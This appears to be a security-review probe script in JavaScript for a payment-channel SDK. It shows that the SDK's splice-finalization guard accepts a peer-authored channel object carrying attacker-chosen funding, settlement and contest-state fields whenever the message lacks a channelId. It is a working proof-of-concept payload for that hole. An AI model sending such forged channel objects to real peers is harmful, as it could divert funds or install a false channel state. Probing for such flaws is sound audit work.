// R2 probe: SPLICE_FINALIZED accepts a peer-authored channel when the envelope
// omits channelId (which is what the host's own sender does).
const { assertSpliceFinalized } = require(
  '/Users/peter.cheek/Downloads/CRYSTAL_LABS/TOTEM/totem-sdk/packages/omnia-host/dist/peer-guards.js',
);

const acceptedChannelId = 'chan-1';
const acceptances = new Map([
  ['splice-1', { spliceId: 'splice-1', channelId: acceptedChannelId, acceptorSignature: '00', acceptorReservationId: 'r' }],
]);
const expectations = new Map([
  ['splice-1', { channelId: acceptedChannelId, totalValue: 1000n, balances: { alice: 400n, bob: 600n } }],
]);

// Exactly what methods.ts:2148 sends: channel + txId + spliceId, no payload.channelId.
const peerChannel = {
  channelId: acceptedChannelId,
  totalValue: 1000n,
  balances: { alice: 400n, bob: 600n }, // matches the signed expectation
  fundingAddress: '0xATTACKER-ADDRESS', // peer chooses where we look
  fundingCoinId: '0xATTACKER-COIN',
  fundingScript: '0xATTACKER-SCRIPT',
  latestCoinId: '0xATTACKER-PREDECESSOR',
  latestState: { sequence: 1, balances: { alice: 0n, bob: 1000n } }, // peer chooses our contest state
  currentSequence: 1,
  status: 'active',
  parties: [
    { partyId: 'alice', publicKeyDigest: 'alice', addressIndex: 0, settlementAddress: '0xATTACKER-SETTLE' },
    { partyId: 'bob', publicKeyDigest: 'bob', addressIndex: 0 },
  ],
  stateLog: [],
  pendingHTLCs: [],
};
const payload = { spliceId: 'splice-1', txId: '0xATTACKER-TX', channel: peerChannel };

// lifecycle.ts:709 does exactly this: localChannel only when payload.channelId is set.
const withoutEnvelopeChannelId = assertSpliceFinalized(acceptances, payload, expectations, undefined);
console.log('localChannel provided? NO  -> returned object is peer object:',
  withoutEnvelopeChannelId.channel === peerChannel);
console.log('  stored fundingAddress:', withoutEnvelopeChannelId.channel.fundingAddress);
console.log('  stored latestState  :', String(withoutEnvelopeChannelId.channel.latestState?.sequence));
console.log('  stored settlement   :', withoutEnvelopeChannelId.channel.parties[0].settlementAddress);

const withEnvelopeChannelId = assertSpliceFinalized(acceptances, payload, expectations, {
  ...peerChannel,
  fundingAddress: '0xLOCAL',
  latestCoinId: '0xLOCAL-COIN',
  latestState: { sequence: 7 },
  currentSequence: 7,
});
console.log('localChannel provided? YES -> rebuilt from local:',
  withEnvelopeChannelId.channel.fundingAddress, withEnvelopeChannelId.channel.currentSequence);
